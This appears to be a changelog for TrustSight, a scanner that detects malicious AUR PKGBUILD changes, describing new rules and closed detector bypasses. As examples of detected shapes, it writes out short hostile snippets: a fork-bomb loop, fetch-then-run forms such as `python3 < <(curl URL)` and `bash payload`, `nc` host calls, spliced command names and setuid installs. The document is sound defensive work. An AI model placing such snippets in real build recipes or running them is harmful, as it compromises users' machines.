- **Typed file metadata and three structural rules.** `DiffFile` now carries git's file modes, rename source and destination, and added-file status, so a mode-only or rename-only section is visible. Three rules read it: **C018 Executable File Committed** (MEDIUM), **C019 File Renamed** (INFO) and **C026 Empty File Added** (INFO). The parser schema bumps to v2 and the projection baseline is regenerated; the change is purely additive.
- **X033 plus four fetch/exec fixes.** **X033 File With No Provenance Executed** (HIGH) fires when a build function runs a file at the `$srcdir` root that the recipe neither declares, writes, nor fetches inline. With it: `H082` reads `wget -i`/`aria2c --input-file` addresses from their heredoc and treats python/perl/ruby as executors; `H083` resolves `${var}` in source entries; `H101` makes a pinned tarball replaced by a floating VCS entry HIGH; `H077`/`H016` add FreeBSD `fetch`; and the tokenizer handles `declare`/`local` option runs and glued-suffix paths (`"$srcdir"/x.sh`).
- **C031 Boot Or System Image Tool Run During Build.** A build-time function that runs `mkinitcpio`, `grub-install`/`grub-mkconfig`, `update-initramfs`, `dracut`, `bootctl`, `guestfish`, `virt-customize` or `virt-sysprep` now fires HIGH. `H095` covered these only when they named a path from the source tree, so the live-host form scored 0. Install hooks stay out of scope, where these run legitimately.
- **`scripts/scan_benign.py`.** A parallel, one-pass benign-corpus scanner that reuses the calibration worker pool, so a rule can be checked across the whole corpus without a serial loop.
- **A container install test.** `tests/test_container_install.py` builds the release tarball and installs it in a disposable Arch container, automating the manual `makepkg -si` step. It is gated behind `TRUSTSIGHT_CONTAINER=1` and run by a `container-install` CI job.

### Changed

- **The assurance-layers documentation was rewritten for readers.** The section no longer describes the categories as a sequence an attacker walks. The overview opens with a worked example (a diff, the finding, the report lines) and a plain-language glossary; Part 1 is "Evidence categories and rule mapping" with a table generated from `trustsight.layers`; Part 2 is "How to add a useful new detector"; Part 3 is "Reporting"; and Part 4 separates the implementation gates from the empirical results and states that the harness results are not yet published. `security.md` now frames three assurance levels (implementation, empirical coverage, external evaluation).
- **Detector metadata names shared dependencies.** `trustsight.detectors` records each series' mechanism, evidence source and shared infrastructure (tokenizer, parser, history DB, corpus), so two rules that share a dependency are visible rather than assumed independent. A gate enforces it.
- **The layer profile separates detection from coverage.** Each layer reports `detection` (`fired`/`none`) and `coverage` (`complete`/`incomplete`/`not_applicable`), so a finding cannot hide that its layer was also unread. The derived `status` is kept for one release.
- **A layer is a kind of evidence, not a stage.** The verdict lists the fired categories instead of naming a "deepest" layer, and `layers.observed_layers` records only the categories that fired. The harness's `minimum_layer_cut` is now the exact smallest set of fired categories covering every caught attempt, bypasses are counted separately, and `single_layer_failure` reports how many attempts one category's removal lets through.
- **The published figures were re-measured after the new rules.** The C018/C019/C026/C027 rules and the M-series moved the corpus figures (benign zero-rate 68.4 to 68.2, malicious minimum 50 to 60, ruleset trigger 31.6 to 35.3); the flag rate, benign p95 (35), malicious p5 (60) and the 25-point margin are unchanged. The figures JSON, the pages that quote them and the published suite size moved together.
- **H083 fires on every executed declared source, whatever its name.** The rule exempted a downloaded build script (`configure`, `Makefile`, `meson`, ...) that looked like the upstream's own file. `url=` is attacker-declared, so a matching host is not provenance. A declared source executed as a script now fires regardless of host or name, and the provenance helpers are removed with the exemption.
- **Documentation leads with the evidence report, not the score.** The landing page describes what a run produces (findings, change summary, coverage gaps, verdict) with the score on request, and the README's scoring section is demoted. A new `docs/reference/glossary.md` defines the vocabulary once, and the assurance-layers pages gain complete examples and visual guides. Two notes say to scan the corpus and re-check campaigns through the parallel pools, never a serial loop.
- **SQLite commits default to WAL `synchronous=NORMAL`.** The old default paid an fsync per commit; on btrfs a write-then-restore cycle drops from about 165 ms to 30 ms, which the harness benefits from most. `TRUSTSIGHT_SQLITE_SYNCHRONOUS=FULL` restores the old behaviour.

### Fixed

- **The assurance layers are a documentation section, not one page.** The explanation page became a top-level section with an overview and four parts, registered in the navigation, with every cross-reference resolving.
- **Four security gates were added for the new surfaces.** `every rule carries exactly one layer`, `boundaries forbid clean exactly when coverage gaps exist`, `the indicator tier mirrors ioc_matches`, and `the layer profile is gap-precise and additive`. `security.md` states the layer axis and documents the boundary object.
- **X032 Command Name Assembled By Splicing** (HIGH) reports an attempt to disguise a command name (`cu""rl`, `su"d"o`, `${IFS}sudo`) only when the disguised word resolves to a security-relevant command; **C028 Build Cache Outside The Build Trees** (INFO) reports a build step that caches outside `$srcdir`.
- **The harness records aligned-hole depth and the minimum-cut distribution**, and `assurance-layers/enforcement.md` matches the code.
- **A006 File Capabilities** (HIGH), **A007 Privileged Surface** (MEDIUM) and **A008 eBPF Artifact** (HIGH) join the artifact rules. `verify_build` carries `l9_divergence` when the artifact and the static analysis disagree, and both profiles stand.
- **T003 Signing Key Rotated** (HIGH) fires when a `validpgpkeys` key is removed and a different one added in one diff. The G002 literal feed reads the recorded index, and indicator campaign tags are pinned by a test.
- **E002 counts the base32 alphabet and E003 gains a bigram entropy.** `scripts/entropy_calibrate.py` measures the E001/E002/E003 distributions and prints conservative floors, run in the calibration job.
- **M001 checks a genuine contradiction** (the claims the run's declarations imply against its structural findings) instead of firing on rule presence, and **M004** reports a historically co-firing construct missing its rule to the harness, never as a package finding.
- **A `[layers]` config table can override a rule's layer** (out-of-range or unknown ids are ignored), and SARIF results carry `properties.layer` for code-scanning consumers. `H099`/`H101`/`H103` are pinned to L1.
- **Two documentation gates were added:** `every report body key is documented` and `boundaries are the coverage view`, so the two views cannot drift.
- **The report schema now documents `layers` and `boundaries`**, lists them in `REPORT_KEYS`, and describes the M/E/T/G/A series. `inspect --verbose` prints the same one-line summary on both renderers.
- **`comparison_base` reached the report body**, and W007 groups under the `no_history` boundary kind to match its gap.
- **Follow-up audit fixes.** `build_novelty_context` answers the source-array question directly; the replay harness reads documents through the parse cache; `X029` stands down when X001/X023 reference the material; an override keyed to a retired id still suppresses its survivor; **C027 Declared Install Script Is Absent** (INFO) fires when `install=` names a file the tree lacks; and H103 findings cite both files and their lines.
- **Conformance fixes.** `DiffDoc.cut_hunks` flags a hunk that parses more lines than its header declares; `fully_vetted` is false whenever `unresolved_assignments` is non-empty; `X029` honours `[thresholds] x029.min_length`; and `X027` can no longer orphan `X026`.
- **The layer registry and report profile.** Every rule carries exactly one layer (`L1`-`L8`) as data in `trustsight.layers`, with per-series defaults and per-rule overrides. The report gains a `layers` object with each layer's status and fired rule ids, and `unreadable` is set for a layer with no finding when the run carried a coverage gap. Additive: no finding, score or verdict changed.
- **S001 catches every constant-loop fork bomb.** The loop arm matched only `while true`, so `until false; do : & done` and the test-expression spellings (`while [ 0 ]`, `while [ 0 = 0 ]`, `while [ -z '' ]`, `while [[ -n x ]]`, `while test 1 = 1`) read as clean. The condition is now evaluated; the dead-loop mirrors (`until true`, `while false`) stay silent.
- **H083 catches absolute-path interpreters and lost its url-less hole.** `/bin/bash file` executing a declared download scored 0; the sink now accepts `/bin/` and `/usr/bin/`. Deleting `url=` no longer disables the foreign-host check.
- **H038 catches slash-normalized `/tmp`.** `cd //tmp` and `cd /./tmp` walked past a literal `/tmp` match; path runs are now folded.
- **R053/R059 catch setuid spelled with `install -m`.** `install -m 4755` now fires like `chmod 4755`; `0755`/`644` stay silent.
- **H076 catches interpreter writes.** `perl -pi`/`ruby -i` in-place edits of absolute paths and inline `open("/etc/...", "a"/"w")` writes are now visible.
- **S002 catches unforced and `find` deletes.** `rm -r` without `-f` and `find ... -delete`/`-exec rm` at a system root now fire.
- **X033 false positives removed.** `python -m build` no longer matches `-m` as a filename, and a project's own `./build` no longer reads as a `$srcdir`-root download.

## [0.18.1] - 2026-10-07

### Added

- **`seed fetch` and `ioc update` report download progress.** A release-channel download draws a bytes/speed/elapsed bar on stderr when the terminal supports it, so the command is no longer silent until its summary line. `--json`, pipes and `NO_COLOR` keep their exact output; the byte cap, the download deadline and the signature-before-read order are unchanged, and the declared `Content-Length` is display-only (an absent or implausible value reads as unknown).

### Fixed

- **`seed fetch` no longer builds a URL that cannot resolve when the releases API is unavailable.** The seed lives only on `baseline-*` releases, so a `baseline-*` asset now falls back to the configured `[seed] baseline_tag` (shipped: `baseline-2026-09-24`) and refuses outright when there is no fallback, instead of silently retargeting `latest` - a `v*` release that carries no baseline assets. An unauthenticated GitHub API rate limit had made `trustsight seed fetch` return `HTTP 404` for `/latest/download/baseline-seed.tar.gz`, which read as "the seed is missing" rather than "discovery was throttled". Set `baseline_tag = ""` to fail closed rather than use the shipped tag.
- **A `full-aur --since` backfill decides it has caught up from a single clock reading.** The caught-up check compared the drained day's end against a *second* `time.time()` call taken at the end of the cycle, so a wall-clock second boundary falling mid-cycle could leave a genuinely caught-up replay backfilling for one more day. The reading taken when the cycle begins is used now; the outcome is otherwise unchanged.
- **`--limit` is unbounded by default again.** `[limits] default_review_limit` shipped set to 20 and was read by nothing; once the key became effective, that stale shipped value silently narrowed every review to 20 packages. A configured `20` is treated as the legacy value and repaired to 0 (read everything) on the next run; any other configured value is left alone.
- **A dependency array no longer reads past its file.** A `depends=(` left open in a PKGBUILD hunk was continued into the rest of the commit diff, so a LICENSE, a `.patch` and a companion CMakeLists were read as dependencies: litehtml0.9 scored a BSD-3-Clause licence and a CMake diff as 56 novel dependencies through D001, D002, H030 and H098. Dependency extraction is scoped to the PKGBUILD now, and a file boundary closes the open array (a hunk boundary does not, so an array spanning two hunks keeps both additions). The published benign distribution moved with the fix: zero-rate 68.4%, flag rate 9.5%, threshold percentile 90.5, ruleset trigger rate 31.6%.
- **`patch -Np1 -i ../x.patch` no longer reads as executing the patch.** H083's `./path` arm matched the `./` inside `../x.patch` (a declared source), so it fired `executes declared source file 647.patch` while W003 fired `applies a patch ... never read` on the same line (protonup-qt). The `./` arm is anchored to a command position, and H083 stands down when the line is a patch application.

### Changed

- **The calibration baseline is re-measured at 0.18.0 and records all 31 X rates.** `tests/fixtures/baseline.json` still described 0.17.1 and an earlier corpus generation; it is regenerated against the locked 3,739-diff corpus (same content hash), so the recorded strata describe the shipped rules. Every X-series rate is recorded, including the silent zeros, and a new calibration gate fails when a composition rate drifts more than 0.002 (about seven diffs) from its recorded value - the drift is adjudicated in this changelog with a deliberate `scripts/rebaseline.py` run, never a quiet edit. Two gates join it: the S-series payload/lookalike pairs (S004, S005 and S008 gain payload fixtures, and every sabotage rule gains a near-miss lookalike), and the H098 membership invariant (the weight-bearing cluster cannot fire without at least two of its member findings in the same report). The labelled-fixture count moves 184 to 195 with the new fixtures.

## [0.18.0] - 2026-10-07

### Security

- **A declared source URL is no longer accepted as a fetch's address when it is a decoy argument.** Appending a declared `source=()` URL to a no-URL fetch (`git fetch`, `rclone copy`, `wget`/`curl`/`axel` basename forms, `lwp-download`, and the host-form clients) put a scheme on the line, which the unattributed pairing arm read as "attributed fetch elsewhere"; the real fetch, and the later execution of the file it brought, paired with nothing. A URL-derived output path that names a declared source is now discarded, and the arm is entered whenever the line names no output of its own. Explicit output flags (`-o stage.sh`) are unaffected, and an attributed fetch followed by an unrelated execution still does not pair (H082 false-positive control in `tests/test_bypass_closure.py`).
- **A fetch inside `pkgver()` now pairs with an execution.** R051 covers pkgver's network for the classic clients but not `git fetch`/`git pull`, and pkgver was excluded from the fetch-then-execute scope entirely, so `pkgver() { git pull; bash payload; }` scored nothing. The pairing pass now reads pkgver; H016 and the write-then-execute rules are unchanged.
- **The client vocabulary reads `git -C <dir> <verb>`, and the output-flag arms are case-sensitive.** `git -C "$srcdir/x" pull` matched no network client at all, which silenced the pairing for the most common build-helper spelling; and `re.IGNORECASE` let the lowercase `-o` arm claim curl's argument-less capital `-O`, so the URL was captured as the output filename and the real fetch paired with nothing. `(?-i:o)` / `(?-i:O)` pin the flag letters. The same option gap hid `git lfs` and `git push`: both now accept global options before their verb.
- **Measured outcome:** the harness replay of the 1,277-history corpus moves 753 open bypasses to 1, and six tests in `tests/test_bypass_closure.py` cover the decoy shapes, the `pkgver` case, the explicit-output control and the unrelated-execution control.
- **Release artifacts are signed with a key CI does not hold.** The deterministic source tarball ships a detached `trustsight-<version>.tar.gz.sig` made with the pinned commit-signing key; `packaging/aur/PKGBUILD` pins it in `validpgpkeys` and declares the `.sig` as a source, so makepkg and yay verify it on every user's machine. A checksum lives in the same recipe release automation owns, so a GitHub account, token or workflow compromise could rewrite artifact and checksum together; the signature needs the offline key as well. See [release signing](security-design/release-signing.md).

### Fixed

- **A refused reassignment no longer leaves a stale value, and a substituted array is no longer stored shredded.** `pkgver=1` followed by `pkgver=$(date)` kept `1` in the variable table, and `source=($(cmd))` stored `('$(cmd)',)` as entries, so every rule read a value the revision does not have. Both now leave the name out of the tables: readers treat it as "not seen" (A6). The *reported* refusals are unchanged, because the X-series rates are adjudicated on that surface: a name that was ever resolved, or whose array the old reader recorded, is not newly reported. A targeted replay of every affected corpus diff plus a 10% spread (522 diffs) is byte-identical: no finding, score or params moved.

### Changed

- **A diff is parsed once per analysis instead of dozens of times.** The typed parse, the sandbox line split and the lexical scan are memoised per process (bounded, content- or identity-keyed), removing ~65 redundant parses per diff and the worker round-trips each one cost: measured 0.395 to 0.307 s per corpus diff. Output-identical: the full 3,923-diff finding replay and the committed projection baseline are unchanged.
- **The calibration gate and the two analysis-heavy parity harnesses (`finding_parity.py`, `typed_core_parity.py`) accept `--jobs`.** Packages are analysed in worker processes, with each package's global URL prefix precomputed exactly and its diffs kept in order, so a full-corpus run drops from ~50 minutes to ~4. Pattern-safety verdicts (including the generated R013/R047/R048/R152 patterns) are decided once in the parent before the workers start, so a rule cannot vanish under pool load. Library callers stay serial; the CLIs default to `min(8, CPUs)`.
- **The typed-core projection gate is a committed baseline now.** `tests/fixtures/diffdoc-projections.json.gz` holds a per-diff digest of the parse - file attribution, sides, line numbers and hunk arithmetic - checked whole by the calibration CI job; regenerate it deliberately when the parse changes. It replaces the cross-walker comparison, which became self-referential once the readers migrated onto the typed core.
- **R051's shipped client list now reads git's global options before the verb.** `git -C "$srcdir/x" pull`, `git -c … fetch`, `git --git-dir=… clone`, `git lfs …` and `git push` are covered, where the previous pattern saw no client at all. An install that still holds the earlier pattern reports `ruleset_drifted` and fails closed until `trustsight config sync-rules --update` replaces it; both superseded spellings are recorded in `LEGACY_RULE_PATTERNS`.

## [0.17.4] - 2026-10-05

### Fixed

- **The escalated regex-safety decision reads shape, not absolute cost, and supersedes 0.17.3.** 0.17.3 also refused a borderline pattern when its cost at the longer baseline crossed the budget; under load a genuinely linear shipped pattern (ratio near 4 at both lengths) crossed it while the quadratic matcher held 13 and up on every reading, so the shipped-pattern audit and the AUR `check()` failed. The escalated case now takes the smaller of two growth readings at four times the probe length and refuses above 8x, the geometric midpoint of the 4x a linear pattern shows and the 16x a quadratic one shows: the shipped linear patterns measure 3.8 to 4.4 there and the quadratic `sudo` matcher 13 to 25. On a fast machine the first, diluted reading still escalates, so the machine-speed fix 0.17.3 delivered stands.

## [0.17.3] - 2026-10-05

### Fixed

- **The regex safety check is no longer machine-dependent.** `is_superlinear` measured growth at one probe length, and on a fast CPU the fixed match overhead diluted the ratio enough that a quadratic `sudo` matcher was allowed and shipped through the linter; `makepkg`'s `check()` then failed when building the AUR package. A borderline ratio now escalates to a four-times longer baseline and refuses on either the growth ratio or the absolute cost there, so the decision does not depend on machine speed.
- **The `report --diff` read is bounded.** It used an unbounded `read()`, which the security gate refused; it now goes through `read_file_capped`.
- **The published calibration figures are refreshed to the 0.17.2 measurement.** The typed-core rules moved the benign distribution (zero-rate 67.8%, p95 35, flag rate 10.3%, percentile 89.7, margin 25, ruleset trigger rate 32.2%), and the figures and every page that quotes them were updated together.
- **The Docker image workflow resolves the release tag before checkout**, where `gh` has no repository to infer; `GH_REPO` is set for that step.
- **Corpus-dependent tests skip when the locked corpus is not in the checkout**, which is the publishing runner; the hostile-input probe budget moves to 8 seconds with the rationale that the probe is linear and the typed core adds bounded passes, while the 1000-line probe keeps the 30-second quadratic ceiling.

## [0.17.2] - 2026-10-05

### Security

- **The 271 recorded harness bypasses are closed.** The adversarial harness (`trustsight-harness`) held 271 distinct verified bypasses: a fetch whose output grammar named no file, paired with an execution sink the rule set did not read. The fixes, all measured against the harness and the 3,739-diff benign corpus:
  - **H082's unattributed arm.** A client whose output grammar names no file (`sftp`/`ftp`/`ssh`/`nc`, `git fetch`/`pull`, `rclone moveto`/`move`/`bisync`/`copyurl`, `ipfs get`, `aws s3 cp`, `gsutil cp`, `b2 download`, `cvs`, `tftp`, `openssl s_client`, `npx`, a glued or server-decided flag, a fetch-spec-in-file) now pairs with a later execution of an undeclared, non-benign file in the same reachable scope. Pairing crosses makepkg phases in order (`prepare` -> `build` -> `check` -> `package`), treats a loop variable (`bash "$f"`) as an unknown path, follows a rename of a fetched file (`awk '1' repo/x.sh > run.me; escript run.me`), and exempts `$pkgdir` executions. A scheme-bearing URL stays H016's and the attributed arm's, so one command is not scored twice.
  - **Output grammar.** Glued `-o"f"`/`-Ostage.sh`/`-o$f`, `wget -O`, `--output-dir`/`-P`/`aria2c -d`, stdout-dash piped to `tee`, `rclone moveto`/`move`/`bisync`/`copyurl`, `ipfs get CID`, and store destinations that are directories (`aws s3 cp s3://b/s.sh .` now records `s.sh`).
  - **Execution sinks.** `sh -s < f`, interpreter `< f`, process substitution (`python3 < <(curl URL)`), `/dev/fd/N`, and the exotic interpreter set (`escript`, `fennel`, `zx`, `guile`, `racket`, `pwsh`, `julia`, `Rscript`, `deno`, `bun`, `elixir`, `ts-node`, and the rest) in both the fetch-pairing and declared-source collectors.
  - **H016 host forms.** `sftp -b - u@h`, `ftp -n h`, `nc h 4444` and `ssh u@h cmd` yield the bare host, compared against the canonical hosts of `source=()`. `git fetch origin` is deliberately not a host; its chain is H082's.
  - **H083 aliases.** A declared source renamed by a transform (`awk`/`sed`/`cat`/`tee`) and then executed fires H083 with both names.
  - **C001 capability gate.** A version move only downgrades the checksum-tamper signal to C002 when the diff adds no new fetch or script execution in a critical function; a bump used as cover keeps C001 HIGH. `[thresholds] c001.require_capability_signal` (default true) reverts with one flip.
  - **Parser fix.** `<<<` here-strings were mis-parsed as heredoc openers, blanking every following line for the pairing rules; the opener regex now requires `<<` not to be part of `<<<`.
  - **Measured outcome:** `harness regression` 271/271 closed, 0 open. `harness benign` 385/3,739 (10.30%) at the harness's cold threshold, and an exact A/B with the pre-fix tree on the locked corpus is identical (359 flagged, 0 new H082, H016 unchanged at 8, 0 version-bump C001) - the fixes add **zero** benign findings. A round-7 campaign for the previously unmeasurable clients (aws/gsutil/b2/cvs/tftp/openssl s_client/npx) closes 7/7.

### Added

- The typed-core feature set, end to end:
  - **Change-as-data (`ChangeDelta`).** `differ.change_delta()` parses a diff once into files, host/source/checksum/PGP/dependency array deltas and resolved `VersionFacts`; the prose summary renders it for the host, local-source and checksum facts, and every JSON body carries it as a top-level `change` object. A corpus harness (`tests/harness/change_parity.py`, 3,739 diffs) proves the delta reproduces the summary's facts and round-trips through `to_dict`/`from_dict`.
  - **Diff integrity.** The existing `partial_hunk` gap now carries the file, hunk and declared-vs-parsed counts (`partial_hunks` details), and a verdict with an open gap can no longer claim "no structural changes".
  - **SARIF.** `report_to_sarif()` plus `trustsight report --format sarif` and `Report.to_sarif()`: direct rule-id mapping, severity levels, pre-image anchoring for removed-line findings, no fabricated regions, stable `partialFingerprints`. Goldens pin a clean bump, a checksum rotation and a malicious sample; a location-bounds test runs over the corpus.
  - **Document cache.** `DiffDoc`/`RecipeDoc` serialize to versioned JSON (`schema_version` + a tokenizer digest that invalidates automatically); `trustsight.doc_cache` serves `parse_diff_cached`/`parse_recipe_cached`, falling back to a fresh parse on any miss or malformed entry.
  - **`analyze_diff`.** `TrustSight.analyze_diff(diff_text)` runs the pipeline's diff stage with `adapter="diff"`; the text cap is a validated error, and `partial_hunk` applies with full force to pasted diffs.
  - **Reordered arrays.** C014 (Array Order Manipulation, MEDIUM,) fires when a checksum array reorders during a content change or a SKIP moves; the pure reformat stands down via `[thresholds] c014.require_content_change` (default true). Corpus: 0/3,739.
  - **Function-scoped rules.** C015 (Fetch In `package()`, HIGH, re-filed from H100) reads `RecipeDoc.functions` only; H076 already owns the write-outside-`$pkgdir` half. Corpus: 7/3,739 (0.19%), four in `amneziawg-dkms` and three in `apple-fonts`, each a fetch at artifact-assembly time.
  - **Unresolved surfacing and lint.** Every body gains `unresolved_assignments` (name, capped line, file; tokenizer refusals unioned with coverage-known refusals), `inspect` renders an Unresolved constructs section, gaps cross-reference the list by index, and `trustsight lint <path>` reports parse status, arrays (duplicates/SKIP notes), functions, unresolved constructs and the diff-free rules with no score. Additive only: no finding, score or verdict changed.
  - **`.install` analysis.** C016/C017 (re-filed from H102/H103) read complete `.install` hook bodies as functions and attribute findings to the file's own lines; a partial file yields a `partial_file_analysis` coverage gap instead. Corpus: C016 0, C017 0, gap on 21/3,739 (0.56%) - an adjudicated fail-closed change, since a fragment is no longer read as a whole script.
  - **`explain`.** `trustsight explain <package> <rule_id> [--occurrence N]` re-reads the document, re-runs the rule's pattern, and emits the definition, the matching lines with both line numbers, the `ChangeDelta` facts and any external input with its cached value.
  - **Corpus as documents.** Per observed version, `RecipeDoc` scalars and array tuples are indexed (`recipe_observations`, `recipe_array_observations`) behind `array_seen_before()` / `tuple_observation_count()`, bounded per package; the corpus builder records on `--record`. Rule consumption awaits the warm re-measurement the D-series precedent requires.
  - **Property-based parser tests.** Hypothesis generators (lying counts, header-spelling content, binary markers, headerless/interleaved files, empty hunks) assert the five `DiffDoc` invariants and the never-traceback contract.
- The refusal family and ownership resolver. `resolve_ownership()` applies a declarative owner→yields-to table after production (a measured no-op on the locked corpus, where no line carries two techniques). X026 (Unresolved Constructs In Executable Positions) fires on tokenizer refusals referenced from build/prepare/check/package; X027 (Refusal Cluster, CRITICAL) on two or more distinct ones; X030 (ANSI-C Quoted Content In Commands) on command-position `$'...'` literals with hex/octal spelling that does not decode to a benign value; X029 (Encoded Material At Rest, MEDIUM) on long base64/base32/hex literals with no decoder in the diff; X031 (Build Reads Non-Code Text) on a build reading its own PKGBUILD through a transform into an executor; X028 (Pattern Completed Across Commits) joins the immediately preceding recorded review and fires only on a joined-only technique. **Adjudicated benign-corpus rates** (the honest-refusal floor): X026 130/3,739 (3.5%, 27 packages; `CONFIGURE_FLAGS=$(...)`, `VERSION=$(date)`, Windows-ISO helpers), X027 46/3,739 (1.2%, 9 packages - kernel and ISO build machinery), X029 1, X030 0, X031 0, X028 0. The X028 split-fetch fixture (`tests/fixtures/x028-split-fetch/`) fires the joined-only X006 technique when a fetch URL is split by a line continuation across two commits; the join-with-self safety invariant holds and is tested.
- Additional coverage predicates over the existing machinery: C020 (credentials in a gained source URL; evidence redacts the value), C021 (dependency removal during a build change, MEDIUM), C022 (checksum strength downgraded, HIGH - fires only when the strongest array's declaration is actually removed in the diff), C023 (IP-literal gained host, MEDIUM), C024 (an `.install` no `install=` declares, MEDIUM), C025 (hardening option gained, LOW), and R057's client list extended to `git -c http.sslVerify=false`, `GIT_SSL_NO_VERIFY`, `pip --trusted-host`, `npm --strict-ssl=false`, `deno --unsafely-ignore-certificate-errors` and the Node/bun `NODE_TLS_REJECT_UNAUTHORIZED=0` environment switch (cargo has no distinct flag; its transport is git, already covered). **Adjudicated benign-corpus rates**: C020 0, C021 27 (0.72%), C022 43 (1.15%, all declared strongest-array removals), C023 0, C024 12 (0.32%), C025 20 (0.53%), R057 extension 0.
- Resolution coverage: `resolution_coverage` rides every report (`resolved_lines`, `unresolved_lines`, the resolution-coupled R-rules and the subset that fired) and renders under `inspect --verbose`.
- Documentation closures: the R-on-resolved/tokenizer coupling note, H's internal shape-vs-observational taxonomy and H091's C-nature misfile, H029/D002's positional split and the D cold-start abstention, the S-series evidence vacuum, X's measured-shrinkage contract, P's absence-as-signal reading, and a "Known fuzzy edges" section in `docs/reference/rules/nature.md`.

### Changed

- The CLI gains `trustsight explain`, `trustsight report --format sarif` and `trustsight lint`; `docs/reference/cli.md` and `docs/reference/configuration.md` cover their flags and the document-cache environment variables.
- Existing installs can repair the changed R051 and R057 patterns: both old spellings are recorded in `LEGACY_RULE_PATTERNS`, so `config sync-rules --update` replaces them with the shipped ones. Until then an install holding the old pattern reports `ruleset_drifted` and fails closed - the intended behaviour for a run whose detection surface is not the documented one.

- A [Cross-File Consistency](explanation/architecture-and-pipeline.md) page: the recipe-versus-`.SRCINFO`-versus-committed-tree checks that already ship, and how H103 compares the security-relevant fields without firing on a merely stale `.SRCINFO`.

- A typed core for analysis. `trustsight.diffdoc` parses a unified diff once into a `DiffDoc` (files, hunks, classified lines with file attribution and both line numbers), and `trustsight.recipedoc` reads a PKGBUILD once into a `RecipeDoc` (resolved scalars, collected arrays, function bodies, and a first-class `unresolved` list for the forms the tokenizer refuses to guess at). `array_diff(old, new)` turns "how did this array change" into one multiset query. Every legacy diff reader (the line map, the post/pre reconstructions, the checksum and source-array machinery, the network and signing-key walkers, and the rest of the per-module `split_lines` loops) is now a projection or an iteration over the document, so the structural decisions exist exactly once; the bug class where two walkers drifted apart (a finding attributed to the wrong file, an array state machine flushing on the wrong line) has no seam left to live in. No finding, score, file or line changes: the migration was gated on a projection-parity harness (wired into the calibration CI job) and a full-corpus finding replay against a pre-migration baseline (3,919 diffs, byte-identical output, run locally), and a suite guard pins the remaining raw text loops so a new diff walker outside the typed core fails review.
- Two IOC types, `file_path` and `pkgbuild_pattern`, in both the legacy H056 list and the signed IOC federation baseline. `file_path` matches a file a diff added or modified, or one the recipe names (`install=`, a local `source=()` entry). `pkgbuild_pattern` matches added diff lines as a regular expression; it is safety-checked statically at load (a nested quantifier or a quantified alternation is refused, because the measured check the rule linter uses hangs on exactly those) and is capped at CRITICAL, never FATAL, because a shape is a weaker claim than an exact artefact. The corpus pivot understands only `domain`, `hash` and `package`; the two new types describe a file or a line, not a stored corpus reference.
- `data/iocs/atomic-arch-2026-06.json` expanded from three npm package names to the full payload indicator set: `nextfile-js`, the `deps` ELF `sha256`/`md5`, a secondary `sha256`, the Tor C2 onion, the two install-hook paths, the three eBPF pinned maps, and the two wave-3 ANSI-C obfuscation markers. Legitimate or decoy names (`ansi-colors`, `minimist`, `chalk`), the benign paste service `temp.sh`, and the unconfirmed `raw.gitubusercontent.com` typosquat are deliberately excluded, and the choice is recorded in `data/iocs/README.md`.
- `data/aur-compromised/atomic-arch-2026-06/`: a point-in-time exposure reference of 1,913 AUR package names reported compromised (waves 1-2 and wave 3, merged and deduped) plus the 144-package shell-rc spam campaign kept separate. It is **not** an IOC baseline and is never matched by H056, because the malicious commits were reverted and a `package` indicator would flag a clean package forever. Derived from the MIT-licensed `jasonherald/atomic-arch-check` data with a `NOTICE`; the GPL-3.0 and unlicensed trackers are deliberately not merged. `scripts/refresh_aur_compromised.py` refreshes it on demand.
- `TrustSight.analyze_text` (and every text-path analysis, including the full-AUR corpus builder) now runs the IOC federation stage, so `ioc_matches` is populated on that path as it already was on the git/review path. It ran no IOC stage at all, so a baseline imported for a CI checkout or a corpus build matched nothing. The matches are still outside the score. The stage also now extracts registry-install names from the tokenizer-resolved lines as well as the raw text, so a wave-3 package (ANSI-C quoted `bun add`) is caught.
- `full-aur --since YYYY-MM-DD` replays change history instead of starting late: each cycle analyses the packages whose AUR `LastModified` falls in one day of AUR time, empty days are skipped inside the cycle, and the replay joins the live delta stream when it catches up. Built for scanning past campaigns: the cursor persists in the database, so a replay resumes across restarts. Backfill cycles alert through `over_threshold` like any other cycle; the sweep and the adoption feed stay out of them, so a two-year replay cannot distort the live baselines.
- The watcher's webhook document now says what happened, not only that it did: each `over_threshold` entry carries the version transition, the AUR change date, the rules that fired and a link to the AUR package page, and a `--since` replay names the AUR day being analysed in `day`. A `title` summary rides the ntfy header with a tag for the level. The corpus path fetches recipes over cgit rather than cloning, so there is no commit id to report; the AUR `LastModified` and the version transition are the anchors that carry the same information. Once a day the watcher sends a low-priority `trustsight.heartbeat` (ntfy `Priority: 2`) with the cycle counts and the replay day, so silence only ever means "nothing found". Alerts never escalate priority: the urgent tier (ntfy Priority 5) paged at night, which is worse than a quiet panel in the morning, so every alert now arrives at the default priority and the heartbeat alone stays low.
- A package matching an IOC baseline entry is listed in the webhook document's `ioc_matches` whatever it scored: the IOC tier reports outside the heuristic score, so a clean-looking package on the list would never cross the alerting bar. And single-shot cycles (a bootstrap chunk, a plain `full-aur` run) notify like watch cycles; the webhook call used to live only in the watch loop.
- The watcher's alerting bar is configurable: `--over-threshold N` (and the `over_threshold` parameter on `refresh_corpus`/`watch`) puts packages scoring above N in the cycle's `over_threshold` list (default 30, the benign corpus's p95). The list rides the webhook document at the default priority, like every alert.
- `H098` (Naming/Deception Cluster, HIGH) fires when a package's findings carry two or more distinct naming/deception signals (`H029`, `D001`, `D002`, `D004`, `H064`, `C012`, `H053`, `H059`, `H026`). Unlike the weight-0 `H027`/`H043` annotations it is scored, the same safety-first stack `X007` uses in the crossfire family; the members still score individually. Threshold in `[thresholds] h098.min_signals` (default 2).
- `H099` (Source Host Swapped Under A Kept Local Name, HIGH): a `source` entry whose local name survives while the registered domain behind it moved, with no version change. makepkg's cache keys on the local name, so the quiet swap refetches nothing and shows a familiar filename. Registered-domain comparison, so a move between subdomains of the same domain is silent; a version bump suppresses it (C003 records the URL change there). First consumer of the typed recipe states on the diff: pre/post `RecipeDoc`s compared by local name.
- `H100` (Install Hook Added Or Retargeted): the `install=` scalar appears or points at a different hook file. HIGH when the hook script ships in the same diff, MEDIUM when only the declaration moves (the script may predate it). H017 inspects hook content; nothing watched the declaration itself.
- `H092` (Metadata Names A Source The Recipe Does Not) now runs on the review path, not only the full-AUR corpus path: a `review`/`inspect` run reads the `.SRCINFO` at HEAD and compares hosts against the PKGBUILD, the same host-level comparison measured FP-free on the corpus.
